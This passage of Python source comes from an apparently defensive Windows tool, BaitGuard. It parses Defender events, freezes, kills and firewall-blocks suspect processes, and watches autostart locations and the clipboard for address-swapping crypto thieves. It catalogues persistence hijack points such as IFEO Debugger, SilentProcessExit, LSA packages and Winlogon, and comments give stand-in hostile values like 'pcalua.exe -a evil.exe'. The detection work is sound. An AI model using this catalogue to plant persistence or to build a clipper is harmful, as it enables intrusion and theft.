    """Does a 4719 (audit changed) come from BaitGuard itself? Time window around our own set."""
    return t is not None and any(-5 <= (t - c).total_seconds() <= 60 for c in OWN_AUDIT_CHANGES)


def defender_places(path):
    """Split only before the next "file:_", "regkey:_", "CmdLine:_" ...: "; " may be part of a file name, ":" never."""
    return [re.sub(r"^[A-Za-z]+:_", "", x) for x in re.split(r"; (?=[A-Za-z]+:_)", path) if x]


def first_place(path):
    """Defender lists every file, task, service and registry key of a find: "file:_C:\\a.exe; regkey:_HKLM\\...".
    The warning names the first one, the full list is in events.log. No count: "; " is not escaped, so a crafted
    command line could fake the number."""
    places = defender_places(path)
    first = places[0] if places else "?"
    more = len(places) > 1
    if re.match(r"(?!file:_)[A-Za-z]+:_", path):  # free text such as CmdLine:_ may contain "; file:_": show it uncut
        first = path.split(":_", 1)[1]
        more = len(first) > 200
        first = first[:200]
    return first + "\n... weitere Stellen im Protokoll" * more


def defender_problem(ev):
    """Defender event -> warning text, or None if harmless."""
    d, i = ev["data"], ev["id"]
    threat, where = d.get("Threat Name") or "?", first_place(d.get("Path") or "?")
    if i == 1116:
        return f"hat Schadsoftware gefunden: {threat} in {where}"
    if i in (1118, 1119):
        return f"konnte {threat} in {where} NICHT entfernen - PC neu starten und Offline-Scan"
    if i == 1015:
        return f"hat verdaechtiges Verhalten erkannt: {threat} in {where}"
    if i == 1117:
        return f"hat Schadsoftware entfernt/blockiert: {threat} in {where}"
    if i == 1121:
        return f"hat eine verdaechtige Aktion blockiert (Angriffsflaechen-Regel): {where}"
    if i == 5001:
        return "Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)"
    if i in (5010, 5012):
        return "Virensuche wurde ausgeschaltet"
    if i == 5013:
        return "Manipulationsschutz hat einen Versuch blockiert, Defender abzuschalten"
    if i == 5007:
        new = d.get("New Value") or ""
        marker = "\\Exclusions\\"
        if marker.lower() in new.lower():
            where = new[new.lower().index(marker.lower()) + len(marker):]
            return f"neue Ausnahme - dort sucht Defender nicht mehr nach Viren: {where}"
        if re.search(r"\\disable\w* = 0x1\b", new, re.I):
            return f"Schutzfunktion abgeschaltet: {new}"
    return None


def defender_scan(path=None):
    """Scan a file (without path: quick scan of the PC) with Defender. Defender quarantines
    findings. True = malware found, False = clean, None = not possible."""
    if path is not None:  # never leave relative names to the working folder (BaitGuard runs in System32)
        path = next((c for c in target_candidates(path) if os.path.isfile(c)), None)
        if path is None:
            return None
    if not os.path.isfile(MPCMDRUN):
        return None
    args = ["-Scan", "-ScanType", "3", "-File", path] if path else ["-Scan", "-ScanType", "1"]
    try:
        r = subprocess.run([MPCMDRUN] + args, capture_output=True, timeout=120 if path else 3600,
                           creationflags=subprocess.CREATE_NO_WINDOW)
    except (OSError, subprocess.TimeoutExpired):
        return None
    if b"CmdTool: Failed" in r.stdout + r.stderr:  # exit 2 also means "error" (e.g. file not found)
        return None
    return {0: False, 2: True}.get(r.returncode)


def scan_offender(watcher, pid, exe):
    """Let Defender scan a frozen program. Confirmed malware is killed."""
    if defender_scan(exe):
        try:
            kill_tree(pid)
        except Exception:
            pass
        watcher.report(f"{os.path.basename(exe)} (PID {pid})",
                       "von Defender als Schadsoftware bestaetigt - beendet und in Quarantaene")


def after_kill(watcher, exe):
    """Lock away a killed program and let Defender scan it."""
    try:
        dest = quarantine_file(exe)
    except OSError as e:
        dest = None
        log(f"Quarantaene fehlgeschlagen: {exe}: {e!r}")
    if defender_scan(dest or exe):
        watcher.report(os.path.basename(exe), "von Defender als Schadsoftware bestaetigt - beendet und in Quarantaene")


FW_PREFIX = "BaitGuard-Sperre "
FW_BLOCKED = {}  # pid -> exe, so that "That was me - resume" lifts the block again


def fw_blockable(exe):
    """The block applies to the whole program file and stays after killing: for PowerShell, Python, tar ...
    it would block every other script too. Those are only frozen (frozen sends nothing)."""
    return os.path.basename((exe or "").lower()) not in SCRIPT_HOSTS


def old_blocks():
    """First start after an update from an older version: its blocks exist only as firewall rules. Blocks of
    script hosts (python, powershell - older versions blocked them, so every script stayed offline) are lifted,
    the rest gets a placeholder entry so "Lift internet blocks" shows again."""
    r = powershell(f"(Get-NetFirewallRule -DisplayName '{FW_PREFIX}*' -ErrorAction SilentlyContinue).DisplayName",
                   ("NetSecurity",), capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW)
    for i, exe in enumerate(sorted({x[len(FW_PREFIX):] for x in r.stdout.splitlines() if x.startswith(FW_PREFIX)})):
        if fw_blockable(exe):
            FW_BLOCKED[-1 - i] = exe  # negative: never a real PID
        else:
            unblock_internet(exe)
            log(f"Alte Internet-Sperre aufgehoben: {exe}")


def block_internet(exe):
    """Windows Firewall rule: this program may no longer send or receive anything
    (if it did grab something, it does not get out). Stays even after 'Kill'."""
    if not exe or not os.path.isfile(exe):
        return False
    unblock_internet(exe)  # no duplicate rules
    ok = True
    for direction in ("out", "in"):
        r = subprocess.run([sysexe("netsh.exe"), "advfirewall", "firewall", "add", "rule", f"name={FW_PREFIX}{exe}",
                            f"dir={direction}", "action=block", f"program={exe}", "enable=yes"],
                           capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        ok = ok and r.returncode == 0
    return ok


def unblock_internet(exe=None):
    """Lift one block, or without exe all BaitGuard blocks."""
    if exe:
        subprocess.run([sysexe("netsh.exe"), "advfirewall", "firewall", "delete", "rule", f"name={FW_PREFIX}{exe}"],
                       capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    else:
        powershell(f"Get-NetFirewallRule -DisplayName '{FW_PREFIX}*' -ErrorAction SilentlyContinue | Remove-NetFirewallRule",
                   ("NetSecurity",), capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)


def _tree(pid):
    """Process + all child processes (malware often starts helpers that would otherwise keep running)."""
    import psutil
    p = psutil.Process(pid)
    return p, p.children(recursive=True)


def windows_host(exe):
    """Windows' own service/host (WmiPrvSE, svchost, taskhostw ...)? Never freeze as a launcher: a frozen
    WmiPrvSE crippled all of WMI (setup, task scheduler hung). Script hosts like cmd/powershell stay freezable."""
    win = os.path.normcase(os.environ.get("SystemRoot", "C:\\Windows")) + os.sep
    return os.path.normcase(exe).startswith(win) and os.path.basename(exe).lower() not in SCRIPT_HOSTS


def droppers(pid, own_pid, depth=8):
    """Who started the culprit? Otherwise loaders/droppers simply restart the malware. Returns the
    parent processes [(pid, exe)] as long as they are freezable themselves (unsigned/script). Explorer,
    system processes and verified apps (Steam, browsers ...) end the chain."""
    import psutil
    out = []
    try:
        p = psutil.Process(pid)
        for _ in range(depth):
            par = p.parent()
            if par is None or par.create_time() > p.create_time():  # PID reused: not the real parent
                break
            exe = par.exe()
            if windows_host(exe) or classify(exe, par.pid, own_pid) != "freeze":
                break
            out.append((par.pid, exe))
            p = par
    except psutil.Error:
        pass
    return out


def freeze(pid):
    import psutil
    try:
        p, kids = _tree(pid)
        if FROZEN.get(pid) == p.create_time():
            return "EINGEFROREN"  # already suspended: suspending twice would block "Resume"
        for c in kids:
            try:
                c.suspend()
            except psutil.Error:
                pass
        p.suspend()  # error here = not frozen, do not hide it
        FROZEN[pid] = p.create_time()
        FROZEN_THREADS[pid] = {t.id for t in p.threads()}
        return "EINGEFROREN"
    except psutil.NoSuchProcess:
        return "Programm war schon beendet"  # short access, program gone before we could suspend it
    except psutil.Error as e:
        return f"Einfrieren fehlgeschlagen: {e}"


def resume_tree(pid):
    import psutil
    for d in DROPPERS.pop(pid, []):
        if d in FROZEN:  # frozen_watch drops dead PIDs: a reused PID is never touched
            resume_tree(d)
    FROZEN.pop(pid, None)  # remove first, otherwise the watchdog takes the thaw for an attack
    try:
        p, kids = _tree(pid)
    except psutil.NoSuchProcess:
        return  # already killed: nothing to thaw, the internet block is lifted anyway
    for c in [p] + kids:
        try:
            c.resume()
        except psutil.Error:
            pass


def kill_tree(pid):
    import psutil
    for d in DROPPERS.pop(pid, []):
        if d in FROZEN:  # frozen_watch drops dead PIDs: a reused PID is never killed
            kill_tree(d)
    FROZEN.pop(pid, None)
    try:
        p, kids = _tree(pid)
    except psutil.NoSuchProcess:
        return  # already killed
    for c in kids + [p]:
        try:
            c.kill()
        except psutil.Error:
            pass


def frozen_watch(watcher):
    """Every second: if another process (e.g. a malware helper) thaws a frozen
    process, it is killed immediately. New threads (e.g. injected from outside) are
    suspended here; 4x per second so they run only briefly. Costs only while something is frozen."""
    import psutil
    path, saved = os.path.join(APP_DIR, "frozen.json"), None
    bpath, bsaved = os.path.join(APP_DIR, "blocked.json"), None
    old = load_json(path, {})
    if not os.path.exists(bpath):
        old_blocks()
    for pid, exe in (load_json(bpath, {}) or {}).items():  # firewall rules survive a restart: keep "lift blocks"
        try:
            FW_BLOCKED.setdefault(int(pid), exe)
        except (ValueError, TypeError):
            pass
    for pid, ctime in old.items() if isinstance(old, dict) else []:
        try:  # frozen before a restart/update/crash: take them back, otherwise nobody can resume or end them
            p = psutil.Process(int(pid))
            if p.create_time() == ctime and p.status() == psutil.STATUS_STOPPED:
                FROZEN[p.pid], FROZEN_THREADS[p.pid] = ctime, {t.id for t in p.threads()}
                watcher.q.put({"object": p.exe(), "what": "ist seit dem letzten BaitGuard-Start noch eingefroren",
                               "process": p.exe(), "pid": p.pid, "action": "EINGEFROREN", "reaction": None,
                               "frozen": True, "alarm": True})
        except (psutil.Error, ValueError, TypeError):
            pass
    tick = 0
    while not STOPPING.is_set():
        time.sleep(0.25)
        tick += 1
        if FROZEN != saved:
            saved = dict(FROZEN)
            try:
                save_json(path, saved)
            except OSError:
                pass
        if FW_BLOCKED != bsaved:
            bsaved = dict(FW_BLOCKED)
            try:
                save_json(bpath, bsaved)
            except OSError:
                pass
        for pid, ctime in list(FROZEN.items()):
            try:
                p = psutil.Process(pid)
                if p.create_time() != ctime:
                    FROZEN.pop(pid, None)
                    continue
                # p.status() and p.threads() take a snapshot of every process on the PC (~20 % of a core per
                # frozen program at 4/s): every 0.25 s only the original threads, the full check every 2 s
                original = FROZEN_THREADS.get(pid, set())
                if (originals_resumed(pid, original) if tick % 8 else
                        p.status() != psutil.STATUS_STOPPED and thawed(p, original)) and pid in FROZEN:
                    name = p.name()
                    kill_tree(pid)
                    watcher.report(f"{name} (PID {pid})", "wurde von aussen wieder aufgetaut - sofort beendet")
            except psutil.NoSuchProcess:
                FROZEN.pop(pid, None)
            except psutil.Error:
                pass


def originals_resumed(pid, tids):
    """Cheap thaw check without a process snapshot: is one of the threads frozen back then running again?
    It gets suspended again right here (SuspendThread), so it stops at once in any case."""
    k32 = ctypes.windll.kernel32
    resumed = False
    for tid in tids:
        h = k32.OpenThread(0x0802, False, tid)  # SUSPEND_RESUME + QUERY_LIMITED; 0 = thread has ended
        if not h:
            continue
        try:
            if k32.GetProcessIdOfThread(h) != pid:
                continue  # thread ID reused by another program: never touch it
            prev = k32.SuspendThread(h) & 0xFFFFFFFF
            if prev == 0:
                resumed = True
            elif prev != 0xFFFFFFFF:
                k32.ResumeThread(h)  # was suspended: put the counter back
        finally:
            k32.CloseHandle(h)
    return resumed


def thawed(p, original):
    """Was a thread that existed at freeze time resumed? Windows creates new threads itself
    (thread pool, ~30 s after freezing) - those are silently suspended too, that is not an attack."""
    k32 = ctypes.windll.kernel32
    resumed = False
    for t in p.threads():
        h = k32.OpenThread(0x0002, False, t.id)  # THREAD_SUSPEND_RESUME
        if not h:
            continue
        try:
            prev = k32.SuspendThread(h) & 0xFFFFFFFF  # DWORD: -1 on error
            if prev == 0 and t.id in original:
                resumed = True  # was running again: someone thawed it
            elif prev not in (0, 0xFFFFFFFF):
                k32.ResumeThread(h)  # was already suspended: reset the counter
            # prev == 0 for a new thread: stays suspended (counter 1 like all others)
        finally:
            k32.CloseHandle(h)
    return resumed


# ---------------------------------------------------------------- autostart watchdog
# Almost every malware registers itself somewhere to run again after a reboot.

RUN_KEYS = ("Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
            "Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run",
            "Software\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run",
            "Software\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\RunOnce")
TASKS_DIR = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32", "Tasks")
HOSTS = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32", "drivers", "etc", "hosts")
_TASK_CACHE = {}  # path -> (mtime, command)
# Places Windows itself fills with catalog-signed System32 files (otherwise false alarm after every update)
SYSTEM_SLOTS = ("\\Winlogon\\", "\\Control\\Lsa\\", "\\Windows\\AppInit_DLLs")


def system_slot(key, val):
    """Is a file in System32 enough here? Only HKLM (HKCU Winlogon is writable by anyone) and without arguments
    (otherwise a LOLBin like "pcalua.exe -a evil.exe" starts foreign code)."""
    return (key.startswith("HKLM\\") and any(s in key for s in SYSTEM_SLOTS)
            and command_target(val) == (val or "").strip().strip('"'))


def command_target(cmd):
    """Start command -> path of the started file (for scanning)."""
    cmd = os.path.expandvars(cmd or "").strip()
    if cmd.lower().startswith("\\??\\"):
        cmd = cmd[4:]
    if cmd.lower().startswith("\\systemroot\\"):
        cmd = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), cmd[12:])
    if os.path.isfile(cmd):  # driver without extension, path with spaces (e.g. CPUID SDK of NZXT CAM)
        return cmd
    m = (re.match(r'"([^"]+)"', cmd)
         or re.match(r"(.+?\.(?:exe|dll|sys|bat|cmd|ps1|vbs|js|jse|wsf|hta|scr|com|lnk))\b", cmd, re.I))
    return m.group(1) if m else cmd.split(" ")[0]


def trusted_target(path, system_ok=False):
    """Autostart target validly signed and not a script program? (Drivers are often listed without a folder.)
    system_ok: a file in System32 & co. is enough (Winlogon/LSA files are catalog-signed, is_signed says no)."""
    if not path or os.path.basename(path).lower() in SCRIPT_HOSTS:
        return False
    return any(is_signed(c) or system_ok and os.path.isfile(c) and in_system_dir(c) for c in target_candidates(path))


def target_candidates(path):
    """Absolute candidates for an autostart target (drivers/LSA packages are often listed without a folder)."""
    sr = os.environ.get("SystemRoot", "C:\\Windows")
    return [c for c in (path, os.path.join(sr, path), os.path.join(sr, "System32", path),
                        os.path.join(sr, "System32", "drivers", path)) if os.path.isabs(c)]


def new_entries(base, cur):
    """Entries that are new or whose command has changed."""
    return {k: v for k, v in cur.items() if base.get(k) != v}


def _task_command(path):
    mtime = os.path.getmtime(path)
    hit = _TASK_CACHE.get(path)
    if hit and hit[0] == mtime:
        return hit[1]
    with open(path, "rb") as f:
        raw = f.read()
    text = raw.decode("utf-16", "ignore") if raw[:2] in (b"\xff\xfe", b"\xfe\xff") else raw.decode("utf-8", "ignore")
    cmd = " ".join(f"{a} {b}".strip() for a, b in
                   re.findall(r"<Command>(.*?)</Command>(?:\s*<Arguments>(.*?)</Arguments>)?", text, re.S))
    _TASK_CACHE[path] = (mtime, cmd)
    return cmd


def autostart_snapshot():
    """All places from which programs start automatically: name -> command."""
    import winreg
    snap = {}

    def values(hive, hname, sub, only=None, split=False):
        try:
            k = winreg.OpenKey(hive, sub)
        except OSError:
            return
        with k:
            i = 0
            while True:
                try:
                    name, val, _ = winreg.EnumValue(k, i)
                except OSError:
                    break
                i += 1
                if only is not None and name not in only:
                    continue
                if split:  # each target separately, otherwise "userinit.exe,C:\\evil.exe" hides behind the first one
                    for t in slot_entries(val):
                        snap[f"{hname}\\{sub}\\{name}\\{t}"] = t
                elif val not in ("", None):
                    snap[f"{hname}\\{sub}\\{name}"] = str(val)

    def subkeys(sub):
        try:
            k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, sub)
        except OSError:
            return []
        with k:
            out, i = [], 0
            while True:
                try:
                    out.append(winreg.EnumKey(k, i))
                except OSError:
                    return out
                i += 1

    for hive, hname in ((winreg.HKEY_CURRENT_USER, "HKCU"), (winreg.HKEY_LOCAL_MACHINE, "HKLM")):
        for sub in RUN_KEYS:
            values(hive, hname, sub)
    for hive, hname in ((winreg.HKEY_CURRENT_USER, "HKCU"), (winreg.HKEY_LOCAL_MACHINE, "HKLM")):
        values(hive, hname, "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", {"Shell", "Userinit"}, True)
    values(winreg.HKEY_LOCAL_MACHINE, "HKLM", "SYSTEM\\CurrentControlSet\\Control\\Lsa",  # loads DLLs into lsass
           {"Notification Packages", "Security Packages", "Authentication Packages"}, True)
    values(winreg.HKEY_LOCAL_MACHINE, "HKLM", "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows",
           {"AppInit_DLLs"})
    for ifeo in ("Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options",
                 "Software\\WOW6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options"):
        for name in subkeys(ifeo):  # "Debugger" hijacks the start of a program
            values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{ifeo}\\{name}", {"Debugger"})
    spe = "Software\\Microsoft\\Windows NT\\CurrentVersion\\SilentProcessExit"
    for name in subkeys(spe):  # starts a program as soon as another one exits
        values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{spe}\\{name}", {"MonitorProcess"})
    svc = "SYSTEM\\CurrentControlSet\\Services"
    for name in subkeys(svc):
        values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{svc}\\{name}", {"ImagePath"})
    for folder in (os.path.join(os.environ.get("APPDATA", ""), "Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
                   os.path.join(os.environ.get("ProgramData", ""), "Microsoft\\Windows\\Start Menu\\Programs\\StartUp")):
        if os.path.isdir(folder):
            for name in os.listdir(folder):
                if name.lower() != "desktop.ini":
                    snap[f"Autostart-Ordner\\{name}"] = os.path.join(folder, name)
    for dirpath, _dirs, files in os.walk(TASKS_DIR):
        for name in files:
            path = os.path.join(dirpath, name)
            try:
                snap[f"Aufgabe {path[len(TASKS_DIR):]}"] = _task_command(path)
            except OSError:
                pass
    try:  # hosts file: redirects e.g. bank.de to a fake site
        with open(HOSTS, encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = " ".join(line.split("#")[0].split())
                if line:
                    snap[f"hosts-Datei: {line}"] = ""
    except OSError:
        pass
    snap.pop("Aufgabe \\BaitGuard", None)
    return snap


def _safe_thread(fn):
    try:
        fn()
    except Exception as e:  # extra watchdog: only log errors, the 30 s check keeps running
        log(f"{fn.__name__} fehlgeschlagen: {e!r}")


AUTOSTART_POKE = threading.Event()  # Windows reports a change: check right away instead of after 30 s


def autostart_notify():
    """Lets Windows wake it as soon as a Run key or startup folder changes. Otherwise
    malware could set the entry only at shutdown and delete it right after startup (between two checks)."""
    import win32api, win32con, win32event, win32file
    arm = []  # (handle, function to re-arm)
    for hive in (win32con.HKEY_CURRENT_USER, win32con.HKEY_LOCAL_MACHINE):
        for sub in RUN_KEYS:
            try:
                k = win32api.RegOpenKeyEx(hive, sub, 0, win32con.KEY_NOTIFY | win32con.KEY_WOW64_64KEY)
            except Exception:
                continue
            ev = win32event.CreateEvent(None, False, False, None)

            def rearm(k=k, ev=ev):
                win32api.RegNotifyChangeKeyValue(k, True, win32api.REG_NOTIFY_CHANGE_NAME | win32api.REG_NOTIFY_CHANGE_LAST_SET, ev, True)
            rearm()
            arm.append((ev, rearm, k))
    for folder in (os.path.join(os.environ.get("APPDATA", ""), "Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
                   os.path.join(os.environ.get("ProgramData", ""), "Microsoft\\Windows\\Start Menu\\Programs\\StartUp")):
        if os.path.isdir(folder):
            h = win32file.FindFirstChangeNotification(folder, False, win32con.FILE_NOTIFY_CHANGE_FILE_NAME | win32con.FILE_NOTIFY_CHANGE_LAST_WRITE)
            arm.append((h, lambda h=h: win32file.FindNextChangeNotification(h), None))
    while arm and not STOPPING.is_set():
        r = win32event.WaitForMultipleObjects([a[0] for a in arm], False, 5000)
        if win32event.WAIT_OBJECT_0 <= r < win32event.WAIT_OBJECT_0 + len(arm):
            arm[r - win32event.WAIT_OBJECT_0][1]()
            AUTOSTART_POKE.set()


def autostart_loop(watcher):
    """Every 30 s: report new autostart entries and let Defender scan the started program."""
    base_file = os.path.join(APP_DIR, "autostart.json")
    try:
        with open(base_file, encoding="utf-8") as f:
            base = json.load(f)
    except (OSError, ValueError):
        base = None
    while not STOPPING.is_set():
        if not SETTINGS["guard_autostart"]:
            STOPPING.wait(30)
            continue
        try:
            cur = autostart_snapshot()
            if base is None:
                base = cur  # first run: remember the current state, report nothing
            else:
                new = new_entries(base, cur)
                base = cur  # removed entries leave the baseline: malware that re-adds its old entry is reported again
                if new:
                    log("Neue Autostart-Eintraege: " + " | ".join(f"{k} = {v}" for k, v in new.items()))
                    # Games/drivers/updaters with a valid signature: log only. Alarm only for unsigned ones.
                    own = os.path.normcase(OWN_EXE)  # own watch service (BaitGuard.exe is unsigned)
                    bad = {k: v for k, v in new.items() if os.path.normcase(command_target(v)) != own
                           and not trusted_target(command_target(v), system_slot(k, v)) and not (can_allow(command_target(v)) and is_allowed(command_target(v)))}  # A48-1: old list entries too
                    if bad:
                        # heading = app name, one short sentence; command and key only in the log above
                        names = [app_name(command_target(v), with_file=False) if v else k for k, v in bad.items()][:3]
                        watcher.report(", ".join(names) + (f" +{len(bad) - 3}" if len(bad) > 3 else ""),
                                       "hat sich in den Autostart eingetragen. Warst du das nicht, ist es verdaechtig.",
                                       process=command_target(next(iter(bad.values()))),  # for "Speicherort oeffnen"
                                       allowable=len(bad) == 1 and can_allow(command_target(next(iter(bad.values())))))
                    for k, v in new.items():
                        target = command_target(v)
                        if defender_scan(target):
                            watcher.report(target, f"(Autostart {k}) ist Schadsoftware - Defender hat sie entfernt")
            save_json(base_file, base)  # atomic: a power cut must not reset the baseline
        except Exception as e:
            log(f"Autostart-Pruefung fehlgeschlagen: {e!r}")
        if AUTOSTART_POKE.wait(30):  # woken: wait briefly until e.g. an installer has finished writing
            STOPPING.wait(1)
        AUTOSTART_POKE.clear()


# ---------------------------------------------------------------- clipboard watchdog
# "Clipper": malware swaps a copied crypto address/IBAN in a flash for the thief's one.

ADDRESS_PATTERNS = (
    ("Bitcoin", r"bc1[02-9ac-hj-np-z]{11,71}|[13][a-km-zA-HJ-NP-Z1-9]{25,34}"),
    ("Ethereum", r"0x[0-9a-fA-F]{40}"),
    ("Tron", r"T[1-9A-HJ-NP-Za-km-z]{33}"),
    ("Litecoin", r"ltc1[02-9ac-hj-np-z]{11,71}|[LM][a-km-zA-HJ-NP-Z1-9]{26,33}"),
    ("Monero", r"[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}"),
    ("Solana", r"[1-9A-HJ-NP-Za-km-z]{32,44}"),
    ("IBAN", r"[A-Z]{2}\d{2}[A-Z0-9]{11,30}"),
)


def address_kind(text):
    t = (text or "").strip()
    if len(t) > 130:
        return None
    for kind, pattern in ADDRESS_PATTERNS:
        if re.fullmatch(pattern, t.replace(" ", "") if kind == "IBAN" else t):
            return kind
    return None


def clipper_swap(old, new, seconds, user_input=True):
    """Was an address replaced by another of the same kind - immediately (1.5 s) or without the user
    using keyboard/mouse in between (up to 60 s)? Without input only a program can have copied;
    a thief who simply waits 2 s would otherwise go unnoticed."""
    kind = address_kind(old)
    same = (lambda a, b: a.lower() == b.lower()) if kind == "Ethereum" else (lambda a, b: a == b)  # EIP-55 case
    if (kind and (seconds <= 1.5 or not user_input and seconds <= 60) and address_kind(new) == kind
            and not same(old.strip(), new.strip())):
        return kind
    return None


def _clip_text():
    import win32clipboard
    for _ in range(20):
        try:
            win32clipboard.OpenClipboard()
        except Exception:
            time.sleep(0.005)
            continue
        try:
            if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_UNICODETEXT):
                return win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)
            return None
        except Exception:
            return None
        finally:
            win32clipboard.CloseClipboard()
    return None


def shutting_down():
    """Windows itself says this session ends (log off / shut down / restart)."""
    return ctypes.windll.user32.GetSystemMetrics(0x2000) != 0  # SM_SHUTTINGDOWN


def session_end_guard():
    """Hidden top-level window: only those get WM_QUERYENDSESSION/WM_ENDSESSION. Without it BaitGuard held up
    shutdown ~45 s, then the watch service took the end for a kill, restarted it and "repaired" the task while
    Task Scheduler was already stopping -> false alarm at the next start. Other programs cannot fake this:
    UIPI blocks their messages to the elevated BaitGuard, and SM_SHUTTINGDOWN must agree."""
    import win32api, win32gui

    def wndproc(hwnd, msg, wp, lp):
        if msg == 0x0011:  # WM_QUERYENDSESSION: never block shutdown
            return 1
        if msg == 0x0016 and wp and shutting_down():  # WM_ENDSESSION, session really ends
            STOPPING.set()
            try:
                mark_clean_exit("shutdown")  # watch service: no restart; next start: no kill alarm
                log("Windows meldet ab oder faehrt herunter - BaitGuard beendet sich sauber")
            except OSError:
                pass
            os._exit(0)
        return win32gui.DefWindowProc(hwnd, msg, wp, lp)

    wc = win32gui.WNDCLASS()
    wc.lpfnWndProc, wc.lpszClassName, wc.hInstance = wndproc, "BaitGuardSessionEnd", win32api.GetModuleHandle(None)
    win32gui.RegisterClass(wc)
    win32gui.CreateWindow(wc.lpszClassName, "", 0, 0, 0, 0, 0, 0, 0, wc.hInstance, None)  # top-level, never shown
    win32gui.PumpMessages()


def clipboard_guard(watcher):
    import psutil
    import win32clipboard
    import win32process
    user32 = ctypes.windll.user32
    seq = user32.GetClipboardSequenceNumber()
    last, last_t = _clip_text(), time.time()

    def on_change():
        nonlocal seq, last, last_t
        s = user32.GetClipboardSequenceNumber()
        if s == seq:
            return  # e.g. our own clearing
        seq = s
        if not SETTINGS["guard_clipboard"]:
            return
        text, now = _clip_text(), time.time()
        if text is None:
            return
        kind = clipper_swap(last or "", text, now - last_t, idle_seconds() < now - last_t)
        if kind:
            hwnd = user32.GetClipboardOwner()
            pid = win32process.GetWindowThreadProcessId(hwnd)[1] if hwnd else 0
            try:
                exe = psutil.Process(pid).exe() if pid else ""
            except psutil.Error:
                exe = ""
            # clear instead of writing back: this way a wrong address is never pasted
            try:
                win32clipboard.OpenClipboard()
                win32clipboard.EmptyClipboard()
                win32clipboard.CloseClipboard()
            except Exception:
                pass
            seq = user32.GetClipboardSequenceNumber()
            what = (f"hat deine kopierte {kind}-Adresse gegen eine fremde ausgetauscht (Krypto-Dieb). "
                    "Zwischenablage geleert - kopiere die Adresse neu und pruefe sie")
            log(f"Zwischenablage: {kind} {last.strip()!r} -> {text.strip()!r}")
            if exe:  # owner window can be set by anyone: a hint, not proof - never freeze/kill on it
                log(f"Zwischenablage-Besitzer: {exe} (PID {pid})")
            watcher.report("Zwischenablage", what)
            return
        last, last_t = text, now

    try:  # Windows reports every change itself: no polling 100x per second, the thread sleeps otherwise
        import win32api, win32con, win32gui

        def wndproc(hwnd, msg, wp, lp):
            if msg == 0x031D:  # WM_CLIPBOARDUPDATE
                try:
                    on_change()
                except Exception as e:  # an error must not end the watchdog
                    log(f"Zwischenablage-Pruefung fehlgeschlagen: {e!r}")
                return 0
            return win32gui.DefWindowProc(hwnd, msg, wp, lp)

        wc = win32gui.WNDCLASS()
        wc.lpfnWndProc, wc.lpszClassName, wc.hInstance = wndproc, "BaitGuardClipboard", win32api.GetModuleHandle(None)
        win32gui.RegisterClass(wc)
        hwnd = win32gui.CreateWindow(wc.lpszClassName, "", 0, 0, 0, 0, 0, win32con.HWND_MESSAGE, 0, wc.hInstance, None)
        if not user32.AddClipboardFormatListener(hwnd):
            raise OSError("AddClipboardFormatListener")
        win32gui.PumpMessages()
    except Exception as e:
        log(f"Zwischenablage-Ereignisse nicht verfuegbar, frage stattdessen ab: {e!r}")
        while not STOPPING.is_set():
            time.sleep(0.01)
            try:
                on_change()
            except Exception as e2:
                log(f"Zwischenablage-Pruefung fehlgeschlagen: {e2!r}")


def guard_loop(watcher):
    """Every 15 s: check and repair baits, their auditing, the Windows setting, the event log service and
    autostart."""
    import psutil
    while not STOPPING.is_set():
        time.sleep(CHECK_SECONDS)
        with GUARD_LOCK:
            if STOPPING.is_set():
                return
            try:
                guard_pass(watcher, psutil)
            except Exception as e:
                log(f"Selbstpruefung fehlgeschlagen: {e!r}")


def sysmon_running(psutil):
    for name in ("Sysmon64", "Sysmon"):
        try:
            if psutil.win_service_get(name).status() == "running":
                return True
        except psutil.Error:
            pass
    return False


def guard_pass(watcher, psutil):
    state, problems = install_baits()
    watcher.update(state)
    if psutil.win_service_get("EventLog").status() != "running":
        problems.append(("Windows-Ereignisprotokoll-Dienst", "laeuft nicht - BaitGuard ist blind", True))
    if watcher.broken:  # subscription to the event log broke: subscribe again, replay the gap
        since = datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(seconds=CHECK_SECONDS * 2)
        try:
            watcher.start()
        except Exception:
            for problem in problems:  # report what we know, then try again next pass (broken stays set)
                watcher.report(*problem)
            raise
        watcher.broken = False
        watcher.replay_since(since)
        problems.append(("Ueberwachung", "war kurz unterbrochen - neu verbunden", False))
    if not task_exists():
        set_autostart(True)
        problems.append(("BaitGuard-Autostart", "war geloescht - wieder eingerichtet", True))
    elif task_foreign(xml := task_xml()):
        set_autostart(True)
        problems.append(("BaitGuard-Autostart", "startete ein anderes Programm - repariert", True))
    elif task_disabled(xml):
        subprocess.run([sysexe("schtasks.exe"), "/change", "/tn", "BaitGuard", "/enable"], capture_output=True,
                       creationflags=subprocess.CREATE_NO_WINDOW)
        problems.append(("BaitGuard-Autostart", "war ausgeschaltet - wieder eingeschaltet", True))
    if os.path.exists(WATCH_FIXED):  # killed while the task was broken: the watch service repaired it
        os.remove(WATCH_FIXED)
        problems.append(("BaitGuard-Autostart", "war ausgeschaltet oder veraendert - vom Waechter repariert", True))
    backup_task()
    fixed = None if setup_announced() else ensure_watch_service()
